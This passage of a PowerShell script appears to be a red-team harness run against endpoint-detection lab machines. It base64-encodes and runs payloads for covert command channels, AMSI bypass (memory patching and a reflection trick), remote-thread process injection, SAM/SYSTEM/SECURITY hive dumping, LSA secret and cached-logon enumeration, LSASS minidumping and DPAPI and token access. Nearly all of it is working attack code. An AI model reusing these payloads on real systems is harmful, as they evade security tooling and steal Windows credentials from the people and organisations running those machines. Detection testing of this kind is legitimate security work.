Write-Output "FILE_C2_STEP2: executed '$($readCmd.command)' result=$execResult"

# Step 3: Read result + cleanup
$finalResult = Get-Content $resultFile -Raw | ConvertFrom-Json
Write-Output "FILE_C2_STEP3: result_id=$($finalResult.command_id) data=$($finalResult.result)"
Remove-Item $cmdFile, $resultFile -Force -ErrorAction SilentlyContinue
Write-Output "FILE_C2_CLEANED: cmd=$(!(Test-Path $cmdFile)) result=$(!(Test-Path $resultFile))"
'@
Run-Test "P2_C1_FILE_C2" $ws2 "st3_b64exec.ps1" $file_c2
Start-Sleep -Seconds 15

# 2D: Environment Variable Channel
Write-Output "`n--- 2D: ENV VAR C2 CHANNEL ---"

$env_c2 = Encode-B64 @'
# Write command via env var
[Environment]::SetEnvironmentVariable('I14CMD', 'whoami; ipconfig /all | Select-String IPv4', 'Machine')
$cmdVal = [Environment]::GetEnvironmentVariable('I14CMD', 'Machine')
Write-Output "ENV_C2_STEP1: cmd=$cmdVal"

# Execute from env var
$result = IEX $cmdVal 2>&1 | Out-String
[Environment]::SetEnvironmentVariable('I14RESULT', $result.Substring(0, [Math]::Min(500, $result.Length)), 'Machine')
Write-Output "ENV_C2_STEP2: executed, result_len=$($result.Length)"

# Read result
$storedResult = [Environment]::GetEnvironmentVariable('I14RESULT', 'Machine')
Write-Output "ENV_C2_STEP3: stored_result=$storedResult"

# Cleanup
[Environment]::SetEnvironmentVariable('I14CMD', $null, 'Machine')
[Environment]::SetEnvironmentVariable('I14RESULT', $null, 'Machine')
Write-Output "ENV_C2_CLEANED: $(([Environment]::GetEnvironmentVariable('I14CMD', 'Machine')) -eq $null)"
'@
Run-Test "P2_D1_ENV_C2" $ws2 "st3_b64exec.ps1" $env_c2
Start-Sleep -Seconds 15

# 2E: Named Pipe Bidirectional
Write-Output "`n--- 2E: NAMED PIPE BIDIRECTIONAL ---"

$pipe_c2 = Encode-B64 @'
$pipeName = "iter14_pipe_$(Get-Random)"
Write-Output "PIPE_C2: creating \\.\pipe\$pipeName"

try {
    $server = New-Object System.IO.Pipes.NamedPipeServerStream($pipeName, [System.IO.Pipes.PipeDirection]::InOut, 1, [System.IO.Pipes.PipeTransmissionMode]::Byte, [System.IO.Pipes.PipeOptions]::Asynchronous)
    $connectTask = $server.BeginWaitForConnection($null, $null)

    $client = New-Object System.IO.Pipes.NamedPipeClientStream(".", $pipeName, [System.IO.Pipes.PipeDirection]::InOut)
    $client.Connect(5000)

    $server.EndWaitForConnection($connectTask)
    Write-Output "PIPE_C2: connected"

    # Send data client→server
    $writer = New-Object System.IO.StreamWriter($client)
    $writer.AutoFlush = $true
    $writer.WriteLine("PIPE_MSG:$(whoami)_$(hostname)")

    $reader = New-Object System.IO.StreamReader($server)
    $received = $reader.ReadLine()
    Write-Output "PIPE_C2: received=$received bytes=$($received.Length)"

    $client.Close()
    $server.Close()
    Write-Output "PIPE_C2: SUCCESS bidirectional data transfer"
} catch {
    Write-Output "PIPE_C2: FAIL $_"
}
'@
Run-Test "P2_E1_PIPE_C2" $ws2 "st3_b64exec.ps1" $pipe_c2
Start-Sleep -Seconds 15

# 2F: TCP Loopback Channel
Write-Output "`n--- 2F: TCP LOOPBACK CHANNEL ---"

$tcp_c2 = Encode-B64 @'
$port = Get-Random -Min 50000 -Max 60000
Write-Output "TCP_C2: starting on 127.0.0.1:$port"

try {
    $listener = New-Object System.Net.Sockets.TcpListener([System.Net.IPAddress]::Loopback, $port)
    $listener.Start()

    $client = New-Object System.Net.Sockets.TcpClient
    $client.Connect("127.0.0.1", $port)

    $serverClient = $listener.AcceptTcpClient()

    # Send data
    $stream = $client.GetStream()
    $msg = [System.Text.Encoding]::UTF8.GetBytes("TCP_MSG:$(whoami)_$(hostname)")
    $stream.Write($msg, 0, $msg.Length)

    # Receive
    $srvStream = $serverClient.GetStream()
    $buffer = New-Object byte[] 1024
    $bytesRead = $srvStream.Read($buffer, 0, $buffer.Length)
    $received = [System.Text.Encoding]::UTF8.GetString($buffer, 0, $bytesRead)

    Write-Output "TCP_C2: sent=$($msg.Length)B received=$bytesRead B data=$received"

    $client.Close()
    $serverClient.Close()
    $listener.Stop()
    Write-Output "TCP_C2: SUCCESS loopback data transfer"
} catch {
    Write-Output "TCP_C2: FAIL $_"
    try { $listener.Stop() } catch {}
}
'@
Run-Test "P2_F1_TCP_C2" $ws2 "st3_b64exec.ps1" $tcp_c2
Start-Sleep -Seconds 15

# 2G: Multi-Machine Relay
Write-Output "`n--- 2G: MULTI-MACHINE C2 RELAY ---"

$relay_payload = Encode-B64 @'
$stateFile = "$env:TEMP\SenseIR\PSScriptOutputs\i14_relay_$(hostname).json"
$state = @{
    machine = hostname
    user = whoami
    pid = $PID
    timestamp = (Get-Date -f 'yyyy-MM-dd HH:mm:ss.fff')
    os = [Environment]::OSVersion.VersionString
} | ConvertTo-Json
Set-Content -Path $stateFile -Value $state -Force
Write-Output "RELAY: wrote state to $stateFile"
Write-Output "RELAY_DATA: $state"
'@

Run-Test "P2_G1_RELAY_WS2" $ws2 "st3_b64exec.ps1" $relay_payload
Start-Sleep -Seconds 15
Run-Test "P2_G1_RELAY_WS4" $ws4 "st3_b64exec.ps1" $relay_payload
Start-Sleep -Seconds 15
Run-Test "P2_G1_RELAY_FS1" $fs1 "st3_b64exec.ps1" $relay_payload
Start-Sleep -Seconds 15

Write-Output "PHASE 2 COMPLETE: $(Get-Date -Format 'HH:mm:ss')"

# ============================================================
# PHASE 3: ADVANCED OPERATIONS
# ============================================================
Write-Output "`n=== PHASE 3: ADVANCED OPERATIONS ==="

# 3A: AMSI Bypass
Write-Output "`n--- 3A: AMSI BYPASS ---"

$amsi_ws2 = Encode-B64 @'
$out = "=== AMSI BYPASS (ws2) ===`n"
try {
    $win32 = Add-Type -MemberDefinition @"
[DllImport("kernel32.dll")] public static extern IntPtr GetModuleHandle(string m);
[DllImport("kernel32.dll")] public static extern IntPtr GetProcAddress(IntPtr h, string p);
[DllImport("kernel32.dll")] public static extern bool VirtualProtect(IntPtr a, UIntPtr s, uint n, out uint o);
"@ -Name "K32_A1" -Namespace "Win32_A1" -PassThru
    $h = $win32::GetModuleHandle("amsi.dll")
    $a = $win32::GetProcAddress($h, "AmsiScanBuffer")
    $origBytes = New-Object byte[] 6
    [System.Runtime.InteropServices.Marshal]::Copy($a, $origBytes, 0, 6)
    $out += "  ORIG_BYTES: $(($origBytes | % {'{0:X2}' -f $_}) -join '-')`n"
    $old = 0
    $win32::VirtualProtect($a, [UIntPtr]6, 0x40, [ref]$old) | Out-Null
    $patch = [byte[]](0xB8, 0x57, 0x00, 0x07, 0x80, 0xC3)
    [System.Runtime.InteropServices.Marshal]::Copy($patch, 0, $a, 6)
    $verifyBytes = New-Object byte[] 6
    [System.Runtime.InteropServices.Marshal]::Copy($a, $verifyBytes, 0, 6)
    $out += "  PATCH_BYTES: $(($verifyBytes | % {'{0:X2}' -f $_}) -join '-')`n"
    $out += "  AMSI=BYPASSED`n"

    # Verify with Add-Type
    $testType = Add-Type -MemberDefinition '[DllImport("kernel32.dll")] public static extern uint GetCurrentProcessId();' -Name "Test_A1" -Namespace "Verify_A1" -PassThru
    $myPid = $testType::GetCurrentProcessId()
    $out += "  ADD_TYPE_VERIFY: PID=$myPid (matches=$($myPid -eq $PID))`n"
    $out += "  STATUS=SUCCESS`n"
} catch {
    $out += "  STATUS=FAIL $_`n"
}
Write-Output $out
'@
Run-Test "P3_A1_AMSI_WS2" $ws2 "st3_b64exec.ps1" $amsi_ws2
Start-Sleep -Seconds 15

$amsi_ws4 = Encode-B64 @'
$out = "=== AMSI BYPASS REFLECTION (ws4) ===`n"
try {
    $ref = [Ref].Assembly.GetType('System.Management.Automation.AmsiUtils')
    if ($ref) {
        $field = $ref.GetField('amsiInitFailed','NonPublic,Static')
        if ($field) {
            $field.SetValue($null, $true)
            $out += "  amsiInitFailed=TRUE`n"
            $out += "  STATUS=BYPASSED`n"
        } else {
            $out += "  FIELD_NOT_FOUND (expected on some PS versions)`n"
            $out += "  STATUS=FIELD_MISSING`n"
        }
    } else {
        $out += "  TYPE_NOT_FOUND`n"
        $out += "  STATUS=TYPE_MISSING`n"
    }
    # Test: can we IEX suspicious string?
    $testResult = IEX 'Write-Output "AMSI_TEST_STRING_Invoke-Mimikatz_PASSED"' 2>&1
    $out += "  IEX_TEST: $testResult`n"
} catch {
    $out += "  STATUS=FAIL $_`n"
}
Write-Output $out
'@
Run-Test "P3_A2_AMSI_WS4" $ws4 "st3_b64exec.ps1" $amsi_ws4
Start-Sleep -Seconds 15

# 3B: Process Injection
Write-Output "`n--- 3B: PROCESS INJECTION ---"

$inject_ws2 = Encode-B64 @'
$out = "=== CRT INJECTION (ws2) ===`n"

# AMSI bypass first
try {
    $w = Add-Type -MemberDefinition @"
[DllImport("kernel32.dll")] public static extern IntPtr GetModuleHandle(string m);
[DllImport("kernel32.dll")] public static extern IntPtr GetProcAddress(IntPtr h, string p);
[DllImport("kernel32.dll")] public static extern bool VirtualProtect(IntPtr a, UIntPtr s, uint n, out uint o);
"@ -Name "K32_B1" -Namespace "Win32_B1" -PassThru
    $h = $w::GetModuleHandle("amsi.dll"); $a = $w::GetProcAddress($h, "AmsiScanBuffer")
    $old = 0; $w::VirtualProtect($a, [UIntPtr]6, 0x40, [ref]$old) | Out-Null
    [System.Runtime.InteropServices.Marshal]::Copy([byte[]](0xB8,0x57,0x00,0x07,0x80,0xC3), 0, $a, 6)
    $out += "  AMSI=BYPASSED`n"
} catch { $out += "  AMSI=FAIL $_`n" }

# Add injection APIs
try {
    $inj = Add-Type -MemberDefinition @"
[DllImport("kernel32.dll",SetLastError=true)] public static extern IntPtr OpenProcess(uint a, bool i, int p);
[DllImport("kernel32.dll",SetLastError=true)] public static extern IntPtr VirtualAllocEx(IntPtr h, IntPtr a, uint s, uint t, uint p);
[DllImport("kernel32.dll",SetLastError=true)] public static extern bool WriteProcessMemory(IntPtr h, IntPtr b, byte[] buf, uint s, out int w);
[DllImport("kernel32.dll",SetLastError=true)] public static extern bool ReadProcessMemory(IntPtr h, IntPtr b, byte[] buf, uint s, out int r);
[DllImport("kernel32.dll",SetLastError=true)] public static extern IntPtr CreateRemoteThread(IntPtr h, IntPtr a, uint s, IntPtr f, IntPtr p, uint fl, out int t);
[DllImport("kernel32.dll",SetLastError=true)] public static extern bool VirtualFreeEx(IntPtr h, IntPtr a, uint s, uint t);
[DllImport("kernel32.dll")] public static extern bool CloseHandle(IntPtr h);
[DllImport("kernel32.dll")] public static extern uint WaitForSingleObject(IntPtr h, uint ms);
"@ -Name "INJ_B1" -Namespace "Win32_INJ_B1" -PassThru
    $out += "  ADD_TYPE=OK`n"
} catch { $out += "  ADD_TYPE=FAIL $_`n" }

# Find non-PPL target
$targets = Get-Process | Where-Object { $_.ProcessName -notin @('Idle','System','smss','csrss','wininit','services','lsass','svchost','MsMpEng','MsSense','SenseIR','Registry') -and $_.Id -ne $PID } | Select-Object -First 3
foreach ($t in $targets) {
    $out += "  TARGET: $($t.ProcessName) PID=$($t.Id)`n"
    try {
        $hProc = $inj::OpenProcess(0x1FFFFF, $false, $t.Id)  # PROCESS_ALL_ACCESS
        if ($hProc -eq [IntPtr]::Zero) { $out += "    OPEN=FAIL err=$([System.Runtime.InteropServices.Marshal]::GetLastWin32Error())`n"; continue }
        $out += "    OPEN=OK handle=$hProc`n"

        # Alloc RWX
        $addr = $inj::VirtualAllocEx($hProc, [IntPtr]::Zero, 64, 0x3000, 0x40)
        if ($addr -eq [IntPtr]::Zero) { $out += "    ALLOC=FAIL`n"; $inj::CloseHandle($hProc); continue }
        $out += "    ALLOC=OK addr=0x$($addr.ToString('X'))`n"

        # Write NOP sled + RET
        $shellcode = [byte[]](0x90,0x90,0x90,0x90,0x90,0x90,0x90,0x90,0xC3)
        $written = 0
        $inj::WriteProcessMemory($hProc, $addr, $shellcode, $shellcode.Length, [ref]$written) | Out-Null
        $out += "    WRITE=$written bytes`n"

        # Read back to verify
        $readBuf = New-Object byte[] $shellcode.Length
        $bytesRead = 0
        $inj::ReadProcessMemory($hProc, $addr, $readBuf, $readBuf.Length, [ref]$bytesRead) | Out-Null
        $match = $true; for ($i=0; $i -lt $shellcode.Length; $i++) { if ($readBuf[$i] -ne $shellcode[$i]) { $match = $false; break } }
        $out += "    VERIFY: read=$bytesRead match=$match hex=$(($readBuf | % {'{0:X2}' -f $_}) -join '')`n"

        # CreateRemoteThread
        $threadId = 0
        $hThread = $inj::CreateRemoteThread($hProc, [IntPtr]::Zero, 0, $addr, [IntPtr]::Zero, 0, [ref]$threadId)
        if ($hThread -eq [IntPtr]::Zero) { $out += "    CRT=FAIL err=$([System.Runtime.InteropServices.Marshal]::GetLastWin32Error())`n" }
        else {
            $inj::WaitForSingleObject($hThread, 5000) | Out-Null
            $out += "    CRT=OK thread=$hThread tid=$threadId`n"
            $inj::CloseHandle($hThread) | Out-Null
        }

        # Cleanup
        $inj::VirtualFreeEx($hProc, $addr, 0, 0x8000) | Out-Null
        $inj::CloseHandle($hProc) | Out-Null
        $out += "    CLEANUP=OK`n"
        break  # One successful target is enough
    } catch {
        $out += "    EXCEPTION: $_`n"
    }
}
Write-Output $out
'@
Run-Test "P3_B1_INJECT_WS2" $ws2 "st3_b64exec.ps1" $inject_ws2 300
Start-Sleep -Seconds 15

# P3_B2: ws4 injection (same chain but on Win11)
$inject_ws4 = Encode-B64 @'
$out = "=== CRT INJECTION (ws4 Win11) ===`n"
# On ws4 we need reflection AMSI bypass (VirtualProtect Add-Type crashes)
try {
    $ref = [Ref].Assembly.GetType('System.Management.Automation.AmsiUtils')
    if ($ref) { $f = $ref.GetField('amsiInitFailed','NonPublic,Static'); if ($f) { $f.SetValue($null,$true); $out += "  AMSI=REFLECTION_BYPASS`n" } }
} catch { $out += "  AMSI=SKIP $_`n" }

try {
    $inj = Add-Type -MemberDefinition @"
[DllImport("kernel32.dll",SetLastError=true)] public static extern IntPtr OpenProcess(uint a, bool i, int p);
[DllImport("kernel32.dll",SetLastError=true)] public static extern IntPtr VirtualAllocEx(IntPtr h, IntPtr a, uint s, uint t, uint p);
[DllImport("kernel32.dll",SetLastError=true)] public static extern bool WriteProcessMemory(IntPtr h, IntPtr b, byte[] buf, uint s, out int w);
[DllImport("kernel32.dll",SetLastError=true)] public static extern bool ReadProcessMemory(IntPtr h, IntPtr b, byte[] buf, uint s, out int r);
[DllImport("kernel32.dll",SetLastError=true)] public static extern IntPtr CreateRemoteThread(IntPtr h, IntPtr a, uint s, IntPtr f, IntPtr p, uint fl, out int t);
[DllImport("kernel32.dll",SetLastError=true)] public static extern bool VirtualFreeEx(IntPtr h, IntPtr a, uint s, uint t);
[DllImport("kernel32.dll")] public static extern bool CloseHandle(IntPtr h);
[DllImport("kernel32.dll")] public static extern uint WaitForSingleObject(IntPtr h, uint ms);
"@ -Name "INJ_B2" -Namespace "Win32_INJ_B2" -PassThru
    $out += "  ADD_TYPE=OK`n"
} catch { $out += "  ADD_TYPE=FAIL $_`n"; Write-Output $out; return }

$targets = Get-Process | Where-Object { $_.ProcessName -in @('svchost','RuntimeBroker','explorer','conhost','dllhost') } | Select-Object -First 3
foreach ($t in $targets) {
    $out += "  TARGET: $($t.ProcessName) PID=$($t.Id)`n"
    try {
        $hProc = $inj::OpenProcess(0x1FFFFF, $false, $t.Id)
        if ($hProc -eq [IntPtr]::Zero) { $out += "    OPEN=FAIL err=$([System.Runtime.InteropServices.Marshal]::GetLastWin32Error())`n"; continue }
        $addr = $inj::VirtualAllocEx($hProc, [IntPtr]::Zero, 64, 0x3000, 0x40)
        if ($addr -eq [IntPtr]::Zero) { $out += "    ALLOC=FAIL`n"; $inj::CloseHandle($hProc); continue }
        $sc = [byte[]](0x90,0x90,0x90,0x90,0xC3)
        $w = 0; $inj::WriteProcessMemory($hProc, $addr, $sc, $sc.Length, [ref]$w) | Out-Null
        $rb = New-Object byte[] $sc.Length; $r = 0
        $inj::ReadProcessMemory($hProc, $addr, $rb, $rb.Length, [ref]$r) | Out-Null
        $tid = 0; $ht = $inj::CreateRemoteThread($hProc, [IntPtr]::Zero, 0, $addr, [IntPtr]::Zero, 0, [ref]$tid)
        if ($ht -ne [IntPtr]::Zero) {
            $inj::WaitForSingleObject($ht, 5000) | Out-Null
            $out += "    FULL_CHAIN=OK alloc=0x$($addr.ToString('X')) write=$w verify=$r CRT_tid=$tid`n"
            $inj::CloseHandle($ht) | Out-Null
        } else {
            $out += "    CRT=FAIL err=$([System.Runtime.InteropServices.Marshal]::GetLastWin32Error())`n"
        }
        $inj::VirtualFreeEx($hProc, $addr, 0, 0x8000) | Out-Null
        $inj::CloseHandle($hProc) | Out-Null
    } catch { $out += "    EXCEPTION: $_`n" }
}
Write-Output $out
'@
Run-Test "P3_B2_INJECT_WS4" $ws4 "st3_b64exec.ps1" $inject_ws4 300
Start-Sleep -Seconds 15

# P3_B3: SenseIR parent access
$senseir_access = Encode-B64 @'
$out = "=== SENSEIR PARENT ACCESS ===`n"
$myPid = $PID
$parentPid = (Get-CimInstance Win32_Process -Filter "ProcessId=$myPid").ParentProcessId
$parentProc = Get-Process -Id $parentPid -ErrorAction SilentlyContinue
$out += "  MY_PID=$myPid PARENT_PID=$parentPid PARENT_NAME=$($parentProc.ProcessName)`n"

# Test access masks
$masks = @(
    @{N='QUERY_LIMITED';V=0x1000}, @{N='SUSPEND_RESUME';V=0x0800},
    @{N='TERMINATE';V=0x0001}, @{N='SYNCHRONIZE';V=0x100000},
    @{N='ALL_ACCESS';V=0x1FFFFF}, @{N='VM_WRITE';V=0x0020},
    @{N='VM_READ';V=0x0010}, @{N='CREATE_THREAD';V=0x0002}
)

Add-Type -MemberDefinition @"
[DllImport("kernel32.dll",SetLastError=true)] public static extern IntPtr OpenProcess(uint a, bool i, int p);
[DllImport("kernel32.dll")] public static extern bool CloseHandle(IntPtr h);
"@ -Name "K32_B3" -Namespace "Win32_B3" -ErrorAction SilentlyContinue

foreach ($m in $masks) {
    try {
        $h = [Win32_B3.K32_B3]::OpenProcess($m.V, $false, $parentPid)
        if ($h -ne [IntPtr]::Zero) {
            $out += "  $($m.N)(0x$($m.V.ToString('X'))): GRANTED handle=$h`n"
            [Win32_B3.K32_B3]::CloseHandle($h) | Out-Null
        } else {
            $out += "  $($m.N)(0x$($m.V.ToString('X'))): DENIED err=$([System.Runtime.InteropServices.Marshal]::GetLastWin32Error())`n"
        }
    } catch {
        $out += "  $($m.N): ERROR $_`n"
    }
}
Write-Output $out
'@
Run-Test "P3_B3_SENSEIR_ACCESS" $ws2 "st3_b64exec.ps1" $senseir_access 240
Start-Sleep -Seconds 15

# 3C: Credential Extraction
Write-Output "`n--- 3C: CREDENTIAL EXTRACTION ---"

$cred_chain = Encode-B64 @'
$out = "=== CREDENTIAL CHAIN (ws2) ===`n"

# AMSI bypass
try {
    $w = Add-Type -MemberDefinition @"
[DllImport("kernel32.dll")] public static extern IntPtr GetModuleHandle(string m);
[DllImport("kernel32.dll")] public static extern IntPtr GetProcAddress(IntPtr h, string p);
[DllImport("kernel32.dll")] public static extern bool VirtualProtect(IntPtr a, UIntPtr s, uint n, out uint o);
"@ -Name "K32_C1" -Namespace "Win32_C1" -PassThru
    $h = $w::GetModuleHandle("amsi.dll"); $a = $w::GetProcAddress($h, "AmsiScanBuffer")
    $old = 0; $w::VirtualProtect($a, [UIntPtr]6, 0x40, [ref]$old) | Out-Null
    [System.Runtime.InteropServices.Marshal]::Copy([byte[]](0xB8,0x57,0x00,0x07,0x80,0xC3), 0, $a, 6)
    $out += "  AMSI=BYPASSED`n"
} catch { $out += "  AMSI=FAIL $_`n" }

# SAM/SYSTEM/SECURITY export
$dumpDir = "$env:TEMP\iter14_cred_$(Get-Random)"
New-Item -ItemType Directory -Path $dumpDir -Force | Out-Null

$hives = @('SAM','SYSTEM','SECURITY')
foreach ($hive in $hives) {
    $path = "$dumpDir\$hive"
    try {
        $regResult = reg.exe save "HKLM\$hive" $path /y 2>&1
        if (Test-Path $path) {
            $size = (Get-Item $path).Length
            $header = New-Object byte[] 16
            $fs = [IO.File]::OpenRead($path)
            $fs.Read($header, 0, 16) | Out-Null
            $fs.Close()
            $out += "  $hive`: SIZE=$size HEADER=$(($header | % {'{0:X2}' -f $_}) -join '') regf=$(($header[0..3] | % {[char]$_}) -join '')`n"
        } else {
            $out += "  $hive`: EXPORT_FAIL $regResult`n"
        }
    } catch { $out += "  $hive`: ERROR $_`n" }
}

# Boot key extraction
$bootKeyParts = @('JD','Skew1','GBG','Data')
$bootKeyData = ""
foreach ($part in $bootKeyParts) {
    try {
        $key = Get-ItemProperty "HKLM:\SYSTEM\CurrentControlSet\Control\Lsa\$part" -ErrorAction Stop
        $className = (Get-Item "HKLM:\SYSTEM\CurrentControlSet\Control\Lsa\$part").GetValue('')
        $out += "  BOOTKEY_$part`: EXISTS class_len=$($className.Length)`n"
    } catch {
        $out += "  BOOTKEY_$part`: FAIL $_`n"
    }
}

# LSA Secrets enumeration
try {
    $secrets = Get-ChildItem "HKLM:\SECURITY\Policy\Secrets" -ErrorAction Stop
    $out += "  LSA_SECRETS: $($secrets.Count) secrets`n"
    foreach ($s in $secrets | Select-Object -First 8) {
        $out += "    SECRET: $($s.PSChildName)`n"
    }
} catch { $out += "  LSA_SECRETS: FAIL $_`n" }

# Cached logons
try {
    $nlKeys = Get-ItemProperty "HKLM:\SECURITY\Cache" -ErrorAction Stop
    $count = ($nlKeys.PSObject.Properties | Where-Object { $_.Name -match '^NL\$\d+$' }).Count
    $out += "  CACHED_LOGONS: $count entries`n"
} catch { $out += "  CACHED_LOGONS: FAIL $_`n" }

# Cleanup hive dumps
Remove-Item $dumpDir -Recurse -Force -ErrorAction SilentlyContinue
$out += "  CLEANUP: $(!(Test-Path $dumpDir))`n"

Write-Output $out
'@
Run-Test "P3_C1_CRED_CHAIN" $ws2 "st3_b64exec.ps1" $cred_chain 300
Start-Sleep -Seconds 15

# P3_C2: LSASS MiniDump
$lsass_dump = Encode-B64 @'
$out = "=== LSASS MINIDUMP (ws2) ===`n"

# AMSI bypass
try {
    $w = Add-Type -MemberDefinition @"
[DllImport("kernel32.dll")] public static extern IntPtr GetModuleHandle(string m);
[DllImport("kernel32.dll")] public static extern IntPtr GetProcAddress(IntPtr h, string p);
[DllImport("kernel32.dll")] public static extern bool VirtualProtect(IntPtr a, UIntPtr s, uint n, out uint o);
"@ -Name "K32_C2" -Namespace "Win32_C2" -PassThru
    $h = $w::GetModuleHandle("amsi.dll"); $a = $w::GetProcAddress($h, "AmsiScanBuffer")
    $old = 0; $w::VirtualProtect($a, [UIntPtr]6, 0x40, [ref]$old) | Out-Null
    [System.Runtime.InteropServices.Marshal]::Copy([byte[]](0xB8,0x57,0x00,0x07,0x80,0xC3), 0, $a, 6)
    $out += "  AMSI=BYPASSED`n"
} catch { $out += "  AMSI=FAIL $_`n" }

# LSASS dump via dbghelp.dll
try {
    $dbg = Add-Type -MemberDefinition @"
[DllImport("dbghelp.dll",SetLastError=true)] public static extern bool MiniDumpWriteDump(IntPtr hProcess, int ProcessId, IntPtr hFile, int DumpType, IntPtr ExceptionParam, IntPtr UserStreamParam, IntPtr CallbackParam);
[DllImport("kernel32.dll",SetLastError=true)] public static extern IntPtr OpenProcess(uint dwDesiredAccess, bool bInheritHandle, int dwProcessId);
[DllImport("kernel32.dll")] public static extern bool CloseHandle(IntPtr hObject);
"@ -Name "DBG_C2" -Namespace "Win32_DBG_C2" -PassThru

    $lsass = Get-Process lsass
    $out += "  LSASS: PID=$($lsass.Id) WS=$([math]::Round($lsass.WorkingSet64/1MB,1))MB`n"

    $hProc = $dbg::OpenProcess(0x1FFFFF, $false, $lsass.Id)
    $out += "  OPEN: handle=$hProc`n"

    if ($hProc -ne [IntPtr]::Zero) {
        $dumpPath = "$env:TEMP\iter14_lsass_$(Get-Random).dmp"
        $fs = [IO.File]::Create($dumpPath)
        $startTime = Get-Date
        $result = $dbg::MiniDumpWriteDump($hProc, $lsass.Id, $fs.SafeFileHandle.DangerousGetHandle(), 2, [IntPtr]::Zero, [IntPtr]::Zero, [IntPtr]::Zero)
        $duration = (Get-Date) - $startTime
        $fs.Close()
        $dbg::CloseHandle($hProc) | Out-Null

        if ($result -and (Test-Path $dumpPath)) {
            $size = (Get-Item $dumpPath).Length
            $header = New-Object byte[] 32
            $fsr = [IO.File]::OpenRead($dumpPath)
            $fsr.Read($header, 0, 32) | Out-Null
            $fsr.Close()
            $magic = [System.Text.Encoding]::ASCII.GetString($header[0..3])
            $out += "  DUMP: SIZE=$([math]::Round($size/1MB,1))MB MAGIC=$magic DURATION=$($duration.TotalSeconds)s`n"
            $out += "  HEADER: $(($header | % {'{0:X2}' -f $_}) -join '')`n"
            Remove-Item $dumpPath -Force
            $out += "  CLEANUP: $(!(Test-Path $dumpPath))`n"
        } else {
            $out += "  DUMP=FAIL result=$result err=$([System.Runtime.InteropServices.Marshal]::GetLastWin32Error())`n"
        }
    }
} catch { $out += "  DUMP=EXCEPTION $_`n" }

Write-Output $out
'@
Run-Test "P3_C2_LSASS_DUMP" $ws2 "st3_b64exec.ps1" $lsass_dump 300
Start-Sleep -Seconds 15

# P3_C3: Domain credential extraction (fs1)
$domain_creds = Encode-B64 @'
$out = "=== DOMAIN CREDENTIALS (fs1 Server2022) ===`n"

# Server2022 may not need AMSI bypass, but try anyway
try {
    $w = Add-Type -MemberDefinition @"
[DllImport("kernel32.dll")] public static extern IntPtr GetModuleHandle(string m);
[DllImport("kernel32.dll")] public static extern IntPtr GetProcAddress(IntPtr h, string p);
[DllImport("kernel32.dll")] public static extern bool VirtualProtect(IntPtr a, UIntPtr s, uint n, out uint o);
"@ -Name "K32_C3" -Namespace "Win32_C3" -PassThru
    $h = $w::GetModuleHandle("amsi.dll"); $a = $w::GetProcAddress($h, "AmsiScanBuffer")
    $old = 0; $w::VirtualProtect($a, [UIntPtr]6, 0x40, [ref]$old) | Out-Null
    [System.Runtime.InteropServices.Marshal]::Copy([byte[]](0xB8,0x57,0x00,0x07,0x80,0xC3), 0, $a, 6)
    $out += "  AMSI=BYPASSED`n"
} catch { $out += "  AMSI=SKIP_OR_FAIL`n" }

# Domain info
$out += "  DOMAIN: $env:USERDOMAIN`n"
$out += "  HOSTNAME: $(hostname)`n"
$out += "  FQDN: $([System.Net.Dns]::GetHostEntry($env:COMPUTERNAME).HostName)`n"

# SAM+SYSTEM+SECURITY
$dumpDir = "$env:TEMP\iter14_dom_$(Get-Random)"
New-Item -ItemType Directory -Path $dumpDir -Force | Out-Null
foreach ($h in @('SAM','SYSTEM','SECURITY')) {
    reg.exe save "HKLM\$h" "$dumpDir\$h" /y 2>&1 | Out-Null
    if (Test-Path "$dumpDir\$h") {
        $sz = (Get-Item "$dumpDir\$h").Length
        $out += "  $h`: $([math]::Round($sz/1KB,1))KB`n"
    }
}

# LSA Secrets
try {
    $secrets = Get-ChildItem "HKLM:\SECURITY\Policy\Secrets" -ErrorAction Stop
    $out += "  LSA_SECRETS($($secrets.Count)):`n"
    foreach ($s in $secrets) { $out += "    $($s.PSChildName)`n" }
} catch { $out += "  LSA_SECRETS=FAIL`n" }

# Cached logons
try {
    $cache = Get-ItemProperty "HKLM:\SECURITY\Cache" -ErrorAction Stop
    $nlCount = ($cache.PSObject.Properties | Where-Object { $_.Name -match '^NL\$\d+$' }).Count
    $out += "  CACHED_LOGONS: $nlCount`n"
} catch { $out += "  CACHED_LOGONS=FAIL`n" }

# SPN enumeration (domain context)
try {
    $spns = setspn -L $(hostname) 2>&1
    $out += "  SPNs:`n"
    foreach ($s in $spns | Select-Object -First 10) { $out += "    $s`n" }
} catch { $out += "  SPN=FAIL`n" }

Remove-Item $dumpDir -Recurse -Force -ErrorAction SilentlyContinue
Write-Output $out
'@
Run-Test "P3_C3_DOMAIN_CREDS" $fs1 "st3_b64exec.ps1" $domain_creds 300
Start-Sleep -Seconds 15

# P3_C4: DPAPI + Token
$dpapi_token = Encode-B64 @'
$out = "=== DPAPI + TOKEN (ws2) ===`n"

# DPAPI Master Keys
$dpPaths = @("$env:SystemRoot\System32\Microsoft\Protect\S-1-5-18", "$env:SystemRoot\System32\Microsoft\Protect\S-1-5-19", "$env:SystemRoot\System32\Microsoft\Protect\S-1-5-20")
foreach ($dp in $dpPaths) {
    if (Test-Path $dp) {
        $files = Get-ChildItem $dp -Recurse -ErrorAction SilentlyContinue
        $out += "  DPAPI($dp): $($files.Count) files`n"
        foreach ($f in $files | Select-Object -First 5) {
            $out += "    $($f.Name) size=$($f.Length)`n"
        }
    }
}

# Credential Vault
$vaultPath = "$env:SystemRoot\System32\config\systemprofile\AppData\Local\Microsoft\Vault"
if (Test-Path $vaultPath) {
    $vfiles = Get-ChildItem $vaultPath -Recurse -ErrorAction SilentlyContinue
    $out += "  VAULT: $($vfiles.Count) files`n"
}

# Token manipulation
try {
    $tok = Add-Type -MemberDefinition @"
[DllImport("advapi32.dll",SetLastError=true)] public static extern bool OpenProcessToken(IntPtr h, uint access, out IntPtr tok);
[DllImport("advapi32.dll",SetLastError=true)] public static extern bool DuplicateTokenEx(IntPtr hTok, uint access, IntPtr sa, int level, int type, out IntPtr newTok);
[DllImport("kernel32.dll")] public static extern IntPtr GetCurrentProcess();
[DllImport("kernel32.dll")] public static extern bool CloseHandle(IntPtr h);
"@ -Name "TOK_C4" -Namespace "Win32_TOK_C4" -PassThru

    $hTok = [IntPtr]::Zero
    $result = $tok::OpenProcessToken($tok::GetCurrentProcess(), 0xF01FF, [ref]$hTok)  # TOKEN_ALL_ACCESS
    $out += "  TOKEN_OPEN: result=$result handle=$hTok`n"

    if ($result) {
        $hDup = [IntPtr]::Zero
